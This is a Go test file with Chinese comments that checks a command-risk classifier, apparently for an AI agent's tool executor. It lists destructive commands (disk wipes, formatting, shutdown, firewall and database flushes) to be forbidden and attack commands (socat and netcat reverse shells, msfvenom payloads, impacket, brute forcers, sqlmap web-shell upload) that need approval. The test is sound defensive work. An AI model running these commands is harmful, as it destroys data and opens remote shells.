package tools

import "testing"

// v8.2.0 R5（三视角审计·红队 A5）：FORBIDDEN/L2 特征语义化重写——按「动词+目标语义」
// 而非字面序覆盖：dd 乱序/格式化族/断电族/防火墙清空族/缓存销毁族入 FORBIDDEN；
// socat/msfvenom/nc 变体/impacket 族/爆破工具/sqlmap 执行面形态/dd 文件落盘入 L2。
func TestV820R5ForbiddenL2SemanticCoverage(t *testing.T) {
	e := newTestExecutor(t)
	forbidden := []string{
		"dd of=/dev/sda if=/dev/zero",            // 原 L1：正则依赖 if 在前
		"dd if=/dev/zero of=/dev/mapper/vg-root", // 原 L1：字符类无 mapper
		"mke2fs -t ext4 /dev/sdb1",               // 原 L1：mkfs 子串不命中
		"mkswap /dev/sdb2",
		"wipefs /dev/sda",
		"poweroff",                       // 原 L1
		"init 0",                         // 原 L1
		"nft flush ruleset",              // 原 L1
		"ip6tables -F",                   // 原 L1
		"iptables -X",                    // 原 L1：仅 -F
		"iptables -Z",                    // 原 L1
		"redis-cli -h 10.0.0.1 FLUSHALL", // 原 L1：缓存销毁
		"mysqladmin -u root -p drop testdb",
	}
	for _, cmd := range forbidden {
		if got := e.ClassifyRisk(cmd); got != Forbidden {
			t.Errorf("FORBIDDEN %q: 实际 %s", cmd, got)
		}
	}
	l2 := []string{
		"socat TCP-LISTEN:4444,fork EXEC:/bin/sh",               // 原 L1 自动批准
		"nc.traditional -e /bin/sh 10.0.0.1 4444",               // 原 L1：nc\s+-.*-e 不命中变体
		"msfvenom -p linux/x64/shell_reverse_tcp LHOST=1.2.3.4", // 原 L1
		"impacket-wmiexec DOMAIN/user@10.0.0.5",                 // 原 L1
		"patator ssh_login host=10.0.0.1",
		"ncrack -p 22 10.0.0.1",
		"sqlmap -u http://x/id=1 --os-cmd=id", // 原 L1：仅 --dump/--os-shell
		"sqlmap -u http://x/id=1 --file-write=../shell.php",
		"dd if=/dev/zero of=backup.img", // 文件落盘不进 FORBIDDEN，但必须 L2 审批
	}
	for _, cmd := range l2 {
		if got := e.ClassifyRisk(cmd); got != L2High {
			t.Errorf("L2 %q: 实际 %s", cmd, got)
		}
	}
	normal := map[string]string{
		"nmap -sV 127.0.0.1": L0ReadOnly,
		"cat /etc/hostname":  L0ReadOnly,
		"nuclei -list l.txt": L1Write,
	}
	for cmd, want := range normal {
		if got := e.ClassifyRisk(cmd); got != want {
			t.Errorf("正常 %q: 期望 %s 实际 %s", cmd, want, got)
		}
	}
}
